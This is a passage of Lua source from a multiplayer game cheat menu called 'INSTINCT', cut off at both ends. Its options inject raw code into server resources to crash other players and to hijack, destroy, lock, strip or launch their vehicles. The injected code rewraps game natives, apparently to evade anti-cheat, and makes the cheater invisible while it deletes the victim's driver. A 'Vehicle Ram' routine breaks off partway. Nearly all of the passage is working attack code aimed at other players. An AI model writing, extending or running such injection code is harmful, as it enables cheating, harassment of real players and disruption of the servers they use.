                                                            SetPedHearingRange(ped, 0.0)
                                                            SetPedAlertness(ped, 0)
                                                            TaskWanderInArea(ped, coords.x, coords.y, spawnZ, 10.0, 10.0, 10.0)
                                                            SetPedAsNoLongerNeeded(ped)
                                                            table.insert(spawnedPeds, ped)
                                                        end
                                                    end
                                                    Citizen.Wait(250)
                                                end
                                                SetModelAsNoLongerNeeded(pedModel)

                                                Citizen.CreateThread(function()
                                                    Citizen.Wait(3000)
                                                    ForceDeleteAllPeds(spawnedPeds, pedModel)
                                                    isSpawning = false
                                                    hasRun = false
                                                end)
                                            else
                                                isSpawning = false
                                                hasRun = false
                                            end
                                        end

                                        SpawnPedsAtPlayer2()
                                    ]], playerId))
                                end

                                self:Notify("success", "INSTINCT", "Attempted Crash Players on " .. #targetPlayers .. " player(s).", 4000)
                            end
                        },
                    }
                },
                {
                    label = "Vehicle",
                    tabs = {
                        { icon = "", type = "scrollable", value = 1, values = { "Kick From Vehicle", "Delete Vehicle", "Steal Vehicle", "Destroy Vehicle", "Lock Vehicle", "Remove Vehicle Tires", "Launch Vehicle"}, label = "Vehicle Troll",
                            onSelect = function(value)
                                local targetPlayer = nil
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if targetPlayer then
                                    local player = GetPlayerFromServerId(targetPlayer)
                                    if player == -1 then
                                        self:Notify("error", "INSTINCT", "There was an error while trying to kick the player from their vehicle! (ERR:1)", 3000)
                                        CPlayers[targetPlayer] = nil
                                        INSTINCT:UpdateListMenu()
                                        return
                                    end

                                    if not DoesEntityExist(GetVehiclePedIsUsing(GetPlayerPed(player))) then
                                        self:Notify("error", "INSTINCT", "There was an error while trying to kick the player from their vehicle! (ERR:2)", 3000)
                                        return
                                    end

                                    if value == "Kick From Vehicle" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                                                hNative("StartShapeTestRay", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityVisible", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DeletePed", function(originalFn, ...) return originalFn(...) end)
                                                hNative("ClearPedTasksImmediately", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityCoordsNoOffset", function(originalFn, ...) return originalFn(...) end)
                                                hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()

                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end

                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local function RotationToDirection(rot)
                                                    local z = math.rad(rot.z)
                                                    local x = math.rad(rot.x)
                                                    local num = math.abs(math.cos(x))
                                                    return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                                                end

                                                function GetEmptySeat(vehicle)
                                                    local seats = { -1, 0, 1, 2 }

                                                    for _, seat in ipairs(seats) do
                                                        if IsVehicleSeatFree(vehicle, seat) then
                                                            return seat
                                                        end
                                                    end

                                                    return -1
                                                end

                                                local player = PlayerPedId()
                                                local oldCoords = GetEntityCoords(player)
                                                local oldHeading = GetEntityHeading(player)
                                                local function KickFromVehicleNewestV8(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        for i = 1, 1 do
                                                            SetEntityVisible(player, false, false)
                                                            SetEntityAlpha(player, 0, false)
                                                            SetPedIntoVehicle(player, vehicle, 0)
                                                            RequestControl(vehicle, 10)
                                                            DeletePed(driver)
                                                            SetPedIntoVehicle(player, vehicle, -1)
                                                            Wait(25)
                                                            TaskLeaveVehicle(player, vehicle, 16)
                                                            Wait(450)
                                                            SetEntityCoords(player, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                            SetEntityHeading(player, oldHeading)
                                                            SetEntityVisible(player, true, false)
                                                            SetEntityCollision(player, true, true)
                                                            ResetEntityAlpha(player)
                                                            -- DeleteEntity(vehicle)
                                                        end

                                                        Wait(100)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[

                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        KickFromVehicleNewestV8(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    elseif value == "Delete Vehicle" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                                                hNative("StartShapeTestRay", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityVisible", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DeletePed", function(originalFn, ...) return originalFn(...) end)
                                                hNative("ClearPedTasksImmediately", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityCoordsNoOffset", function(originalFn, ...) return originalFn(...) end)
                                                hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()

                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end

                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local function RotationToDirection(rot)
                                                    local z = math.rad(rot.z)
                                                    local x = math.rad(rot.x)
                                                    local num = math.abs(math.cos(x))
                                                    return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                                                end

                                                function GetEmptySeat(vehicle)
                                                    local seats = { -1, 0, 1, 2 }

                                                    for _, seat in ipairs(seats) do
                                                        if IsVehicleSeatFree(vehicle, seat) then
                                                            return seat
                                                        end
                                                    end

                                                    return -1
                                                end

                                                local player = PlayerPedId()
                                                local oldCoords = GetEntityCoords(player)
                                                local oldHeading = GetEntityHeading(player)
                                                local function DeleteVehicleNewest(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        for i = 1, 1 do
                                                            SetEntityVisible(player, false, false)
                                                            SetEntityAlpha(player, 0, false)
                                                            SetPedIntoVehicle(player, vehicle, 0)
                                                            RequestControl(vehicle, 10)
                                                            DeletePed(driver)
                                                            SetPedIntoVehicle(player, vehicle, -1)
                                                            Wait(25)
                                                            TaskLeaveVehicle(player, vehicle, 16)
                                                            Wait(450)
                                                            SetEntityCoords(player, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                            SetEntityHeading(player, oldHeading)
                                                            SetEntityVisible(player, true, false)
                                                            SetEntityCollision(player, true, true)
                                                            ResetEntityAlpha(player)
                                                            DeleteEntity(vehicle)
                                                        end

                                                        Wait(100)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[

                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        DeleteVehicleNewest(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    elseif value == "Steal Vehicle" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                                                hNative("StartShapeTestRay", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityVisible", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DeletePed", function(originalFn, ...) return originalFn(...) end)
                                                hNative("ClearPedTasksImmediately", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityCoordsNoOffset", function(originalFn, ...) return originalFn(...) end)
                                                hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()

                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end

                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local function RotationToDirection(rot)
                                                    local z = math.rad(rot.z)
                                                    local x = math.rad(rot.x)
                                                    local num = math.abs(math.cos(x))
                                                    return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                                                end

                                                function GetEmptySeat(vehicle)
                                                    local seats = { -1, 0, 1, 2 }

                                                    for _, seat in ipairs(seats) do
                                                        if IsVehicleSeatFree(vehicle, seat) then
                                                            return seat
                                                        end
                                                    end

                                                    return -1
                                                end

                                                local player = PlayerPedId()

                                                local function StealVehicleNewest(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        for i = 1, 1 do
                                                            SetPedIntoVehicle(player, vehicle, 0)
                                                            RequestControl(vehicle, 10)
                                                            DeletePed(driver)
                                                            SetPedIntoVehicle(player, vehicle, -1)
                                                            -- Wait(25)
                                                            -- DeleteEntity(vehicle)
                                                        end

                                                        Wait(100)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[

                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        StealVehicleNewest(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    elseif value == "Destroy Vehicle" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                                                hNative("StartShapeTestRay", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityVisible", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DeletePed", function(originalFn, ...) return originalFn(...) end)
                                                hNative("ClearPedTasksImmediately", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityCoordsNoOffset", function(originalFn, ...) return originalFn(...) end)
                                                hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()

                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end

                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local function RotationToDirection(rot)
                                                    local z = math.rad(rot.z)
                                                    local x = math.rad(rot.x)
                                                    local num = math.abs(math.cos(x))
                                                    return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                                                end

                                                function GetEmptySeat(vehicle)
                                                    local seats = { -1, 0, 1, 2 }

                                                    for _, seat in ipairs(seats) do
                                                        if IsVehicleSeatFree(vehicle, seat) then
                                                            return seat
                                                        end
                                                    end

                                                    return -1
                                                end

                                                local player = PlayerPedId()
                                                local oldCoords = GetEntityCoords(player)
                                                local oldHeading = GetEntityHeading(player)

                                                local function DestroVehicleNewest(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        SetEntityVisible(player, false, false)
                                                        SetEntityAlpha(player, 0, false)
                                                        RequestControl(vehicle, 300)
                                                        RequestControl(driver, 300)
                                                        SetPedIntoVehicle(player, vehicle, 0)
                                                        Wait(50)
                                                        DeletePed(driver)
                                                        Wait(50)
                                                        SetPedIntoVehicle(player, vehicle, -1)
                                                        Wait(100)
                                                        for i = 0, 7 do
                                                            SetVehicleTyreBurst(vehicle, i, true, 1000.0)
                                                        end

                                                        for i = 0, 7 do
                                                            SmashVehicleWindow(vehicle, i)
                                                        end
                                                        SetVehicleEngineHealth(vehicle, 0.0)
                                                        SetVehicleEngineHealth(vehicle, -4000.0)
                                                        SetVehicleBodyHealth(vehicle, -4000.0)
                                                        SetVehiclePetrolTankHealth(vehicle, -4000.0)

                                                        SetVehicleEngineOn(vehicle, false, true, true)
                                                        SetVehicleUndriveable(vehicle, true)
                                                        TaskLeaveVehicle(player, vehicle, 16)
                                                        Wait(450)
                                                        SetEntityCoords(player, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                        SetEntityHeading(player, oldHeading)
                                                        SetEntityVisible(player, true, false)
                                                        SetEntityCollision(player, true, true)
                                                        ResetEntityAlpha(player)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[

                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        DestroVehicleNewest(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    elseif value == "Lock Vehicle" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamCoord", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetCamRot", function(originalFn, ...) return originalFn(...) end)
                                                hNative("StartShapeTestRay", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetShapeTestResult", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityVisible", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DeletePed", function(originalFn, ...) return originalFn(...) end)
                                                hNative("ClearPedTasksImmediately", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetEntityCoordsNoOffset", function(originalFn, ...) return originalFn(...) end)
                                                hNative("IsEntityAVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("SetPedIntoVehicle", function(originalFn, ...) return originalFn(...) end)
                                                hNative("PlayerPedId", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()

                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end

                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local function RotationToDirection(rot)
                                                    local z = math.rad(rot.z)
                                                    local x = math.rad(rot.x)
                                                    local num = math.abs(math.cos(x))
                                                    return vector3(-math.sin(z) * num, math.cos(z) * num, math.sin(x))
                                                end

                                                function GetEmptySeat(vehicle)
                                                    local seats = { -1, 0, 1, 2 }

                                                    for _, seat in ipairs(seats) do
                                                        if IsVehicleSeatFree(vehicle, seat) then
                                                            return seat
                                                        end
                                                    end

                                                    return -1
                                                end

                                                local player = PlayerPedId()
                                                local oldCoords = GetEntityCoords(player)
                                                local oldHeading = GetEntityHeading(player)

                                                local function LockVehicleNewest(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        SetEntityVisible(player, false, false)
                                                        SetEntityAlpha(player, 0, false)
                                                        RequestControl(vehicle, 300)
                                                        RequestControl(driver, 300)
                                                        SetPedIntoVehicle(player, vehicle, 0)
                                                        Wait(50)
                                                        DeletePed(driver)
                                                        Wait(50)
                                                        SetPedIntoVehicle(player, vehicle, -1)
                                                        Wait(100)
                                                        SetVehicleDoorsLocked(vehicle, 2)
                                                        SetVehicleDoorsLockedForAllPlayers(vehicle, true)
                                                        SetVehicleDoorsLockedForPlayer(vehicle, PlayerId(), false)
                                                        TaskLeaveVehicle(player, vehicle, 16)
                                                        Wait(450)
                                                        SetEntityCoords(player, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                        SetEntityHeading(player, oldHeading)
                                                        SetEntityVisible(player, true, false)
                                                        SetEntityCollision(player, true, true)
                                                        ResetEntityAlpha(player)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[

                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        LockVehicleNewest(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    elseif value == "Remove Vehicle Tires" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetVehiclePedIsIn", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()
                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end
                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local player = PlayerPedId()
                                                local oldCoords = GetEntityCoords(player)
                                                local oldHeading = GetEntityHeading(player)

                                                local function RemoveTiresNewest(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        SetEntityVisible(player, false, false)
                                                        SetEntityAlpha(player, 0, false)
                                                        RequestControl(vehicle, 300)
                                                        RequestControl(driver, 300)
                                                        SetPedIntoVehicle(player, vehicle, 0)
                                                        Wait(50)
                                                        DeletePed(driver)
                                                        Wait(50)
                                                        SetPedIntoVehicle(player, vehicle, -1)
                                                        Wait(50)
                                                        local vehicles = GetVehiclePedIsIn(PlayerPedId(), false)
                                                        NetworkRequestControlOfEntity(vehicles)
                                                        local timeout = 0
                                                        while not NetworkHasControlOfEntity(vehicles) and timeout < 50 do
                                                            Wait(10)
                                                            timeout = timeout + 1
                                                        end

                                                        local model = GetEntityModel(vehicles)
                                                        if IsThisModelABike(model) or IsThisModelAQuadbike(model) then
                                                            BreakOffVehicleWheel(vehicles, 0, false, false, false, false)
                                                        else
                                                            for i = 0, 7 do
                                                                BreakOffVehicleWheel(vehicles, i, true, false, true, false)
                                                            end
                                                        end

                                                        Wait(200)
                                                        TaskLeaveVehicle(player, vehicle, 16)
                                                        Wait(450)
                                                        SetEntityCoords(player, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                        SetEntityHeading(player, oldHeading)
                                                        SetEntityVisible(player, true, false)
                                                        SetEntityCollision(player, true, true)
                                                        ResetEntityAlpha(player)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[
                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        RemoveTiresNewest(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    elseif value == "Launch Vehicle" then
                                        for i = 1, 2 do
                                            MachoInjectResourceRaw("monitor" or "any", [[
                                                function hNative(nativeName, newFunction)
                                                    local originalNative = _G[nativeName]
                                                    if not originalNative or type(originalNative) ~= "function" then
                                                        return
                                                    end
                                                    _G[nativeName] = function(...) return newFunction(originalNative, ...) end
                                                end

                                                hNative("CreateThread", function(originalFn, ...) return originalFn(...) end)
                                                hNative("Wait", function(originalFn, ...) return originalFn(...) end)
                                                hNative("DoesEntityExist", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetEntityCoords", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetPedInVehicleSeat", function(originalFn, ...) return originalFn(...) end)
                                                hNative("GetVehiclePedIsIn", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkRequestControlOfEntity", function(originalFn, ...) return originalFn(...) end)
                                                hNative("NetworkHasControlOfEntity", function(originalFn, ...) return originalFn(...) end)

                                                local function RequestControl(entity, timeoutMs)
                                                    timeoutMs = timeoutMs or 2000
                                                    local start = GetGameTimer()
                                                    while (GetGameTimer() - start) < timeoutMs do
                                                        if NetworkHasControlOfEntity(entity) then return true end
                                                        NetworkRequestControlOfEntity(entity)
                                                        Wait(0)
                                                    end
                                                    return NetworkHasControlOfEntity(entity)
                                                end

                                                local player = PlayerPedId()
                                                local oldCoords = GetEntityCoords(player)
                                                local oldHeading = GetEntityHeading(player)

                                                local function RemoveTiresNewest(vehicle)
                                                    if not vehicle or not DoesEntityExist(vehicle) then
                                                        return
                                                    end

                                                    local driver = GetPedInVehicleSeat(vehicle, -1)
                                                    if driver ~= 0 and DoesEntityExist(driver) then
                                                        SetEntityVisible(player, false, false)
                                                        SetEntityAlpha(player, 0, false)
                                                        RequestControl(vehicle, 300)
                                                        RequestControl(driver, 300)
                                                        SetPedIntoVehicle(player, vehicle, 0)
                                                        Wait(50)
                                                        DeletePed(driver)
                                                        Wait(50)
                                                        SetPedIntoVehicle(player, vehicle, -1)
                                                        Wait(50)
                                                        local vehicles = GetVehiclePedIsIn(PlayerPedId(), false)
                                                        NetworkRequestControlOfEntity(vehicles)
                                                        local timeout = 0
                                                        while not NetworkHasControlOfEntity(vehicles) and timeout < 50 do
                                                            Wait(10)
                                                            timeout = timeout + 1
                                                        end

                                                        SetEntityVelocity(vehicle, 0.0, 0.0,60.0)

                                                        Wait(200)
                                                        TaskLeaveVehicle(player, vehicle, 16)
                                                        Wait(450)
                                                        SetEntityCoords(player, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                                        SetEntityHeading(player, oldHeading)
                                                        SetEntityVisible(player, true, false)
                                                        SetEntityCollision(player, true, true)
                                                        ResetEntityAlpha(player)
                                                    end
                                                end

                                                CreateThread(function()
                                                    local entityHit = ]] .. GetVehiclePedIsUsing(GetPlayerPed(player)) .. [[
                                                    if entityHit ~= 0 and IsEntityAVehicle(entityHit) then
                                                        RemoveTiresNewest(entityHit)
                                                    end
                                                end)
                                            ]])
                                        end
                                        CPlayers[targetPlayer] = true
                                        self:UpdateListMenu()
                                    end
                                else
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                end
                            end
                        },
                        { type = "button", label = "Vehicle Ram", desc = 'This will ram the selected player',
                            onSelect = function()
                                local targetPlayer = nil
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if targetPlayer then
                                    local player = GetPlayerFromServerId(targetPlayer)
                                    if player == -1 or not DoesEntityExist(GetPlayerPed(player)) then
                                        self:Notify("error", "INSTINCT", "There was an error while trying to ram that player! (ERR:1)", 3000)
                                        CPlayers[targetPlayer] = nil
                                        INSTINCT:UpdateListMenu()
                                        return
                                    end

                                    MachoInjectResource(targetRes, string.format([[
                                        local playerId = GetPlayerFromServerId(%d)
                                        if playerId and playerId ~= -1 then
                                            local targetPed = GetPlayerPed(playerId)
                                            if DoesEntityExist(targetPed) then
                                                local targetCoords = GetEntityCoords(targetPed)
                                                local model = GetHashKey("sultan")
                                                RequestModel(model)
                                                while not HasModelLoaded(model) do
                                                    Wait(0)
                                                end
                                                local spawnCoords = GetOffsetFromEntityInWorldCoords(targetPed, 0.0, -15.0, 0.0)
                                                local veh = CreateVehicle(model, spawnCoords.x, spawnCoords.y, spawnCoords.z, 0.0, true, false)
                                                SetEntityVisible(veh, true, true)
                                                SetVehicleEngineOn(veh, true, true, false)
                                                SetVehicleForwardSpeed(veh, 0.0)
                                                local heading = GetHeadingFromVector_2d(targetCoords.x - spawnCoords.x,targetCoords.y - spawnCoords.y)
                                                SetEntityHeading(veh, heading)
                                                Wait(200)
